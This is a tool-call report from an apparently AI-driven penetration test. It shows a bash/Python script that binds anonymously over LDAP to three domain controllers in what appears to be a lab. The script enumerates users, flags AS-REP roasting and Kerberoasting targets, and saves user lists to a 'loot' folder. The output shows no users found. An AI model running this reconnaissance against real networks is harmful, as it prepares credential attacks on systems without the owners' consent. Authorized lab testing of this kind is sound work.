# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-2
- **Identifier**: ldap_user_enum_three_dcs
- **Call ID**: 3G1DTXldDSCTvuPXxcZYbLu8A1m

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |
    set +e
    mkdir -p /tmp/loot
    echo '=== LDAP 用户枚举（ldap3 anonymous bind）==='
    python3 - <<'PY'
    import ldap3
    from ldap3 import Server, Connection, ALL, SUBTREE, BASE

    DC_LIST = [
        ('192.168.56.10', 'DC=sevenkingdoms,DC=local', 'SEVENKINGDOMS'),
        ('192.168.56.11', 'DC=north,DC=sevenkingdoms,DC=local', 'NORTH'),
        ('192.168.56.12', 'DC=essos,DC=local', 'ESSOS'),
    ]

    for ip, base_dn, realm in DC_LIST:
        print(f'\n=== {realm} @ {ip} base={base_dn} ===')
        try:
            srv = Server(f'ldap://{ip}:389', get_info=ALL, connect_timeout=5)
            c = Connection(srv, auto_bind=True, receive_timeout=10)
            c.search(
                search_base=base_dn,
                search_filter='(objectClass=user)',
                search_scope=SUBTREE,
                attributes=['sAMAccountName', 'userAccountControl', 'servicePrincipalName', 'description', 'memberOf'],
                paged_size=200,
            )
            users = []
            for entry in c.entries:
                sam = str(entry.sAMAccountName) if 'sAMAccountName' in entry else ''
                uac = entry.userAccountControl.value if 'userAccountControl' in entry else None
                spn = [str(s) for s in entry.servicePrincipalName] if 'servicePrincipalName' in entry and entry.servicePrincipalName else []
                desc = str(entry.description) if 'description' in entry and entry.description else ''
                if not sam or sam.endswith('$'):
                    continue
                users.append({'sam': sam, 'uac': uac, 'spn': spn, 'desc': desc})
            # DONT_REQ_PREAUTH = 0x400000 = 4194304
            asrep_candidates = [u for u in users if u['uac'] is not None and (int(u['uac']) & 0x400000)]
            kerberoast_targets = [u for u in users if u['spn']]
            print(f'  total users (no $): {len(users)}')
            print(f'  AS-REP candidates (DONT_REQ_PREAUTH): {len(asrep_candidates)}')
            for u in asrep_candidates:
                print(f'    {u["sam"]:<30} uac={u["uac"]}  desc={u["desc"]}')
            print(f'  Kerberoast targets (with SPN): {len(kerberoast_targets)}')
            for u in kerberoast_targets:
                print(f'    {u["sam"]:<30} spn={u["spn"]}')
            # 写用户清单到文件给 AS-REP 用
            with open(f'/tmp/loot/users_{realm.lower()}.txt', 'w') as f:
                for u in users:
                    f.write(u['sam'] + '\n')
            c.unbind()
        except Exception as e:
            print(f'  ERR {type(e).__name__}: {e}')
    PY
    echo ''
    echo '=== users list files ==='
    ls -la /tmp/loot/ 2>&1
    echo ''
    echo '=== sample users_sevenkingdoms.txt ==='
    head -20 /tmp/loot/users_sevenkingdoms.txt 2>&1
shell: ""
timeout: 120
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 120 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_4197224334.sh
[info] Stdout(stream):
=== LDAP 用户枚举（ldap3 anonymous bind）===

=== SEVENKINGDOMS @ 192.168.56.10 base=DC=sevenkingdoms,DC=local ===
  total users (no $): 0
  AS-REP candidates (DONT_REQ_PREAUTH): 0
  Kerberoast targets (with SPN): 0

=== NORTH @ 192.168.56.11 base=DC=north,DC=sevenkingdoms,DC=local ===
  total users (no $): 0
  AS-REP candidates (DONT_REQ_PREAUTH): 0
  Kerberoast targets (with SPN): 0

=== ESSOS @ 192.168.56.12 base=DC=essos,DC=local ===
  total users (no $): 0
  AS-REP candidates (DONT_REQ_PREAUTH): 0
  Kerberoast targets (with SPN): 0

=== users list files ===
total 88
drwxrwxrwx   2 root root  4096 7月   4 09:56 .
drwxrwxrwt 351 root root 81920 7月   4 09:56 ..
-rw-rw-rw-   1 root root     0 7月   4 09:56 users_essos.txt
-rw-rw-rw-   1 root root     0 7月   4 09:56 users_north.txt
-rw-rw-rw-   1 root root     0 7月   4 09:56 users_sevenkingdoms.txt

=== sample users_sevenkingdoms.txt ===

[info] Execution completed in 0s
``````````

## STDERR

(empty)
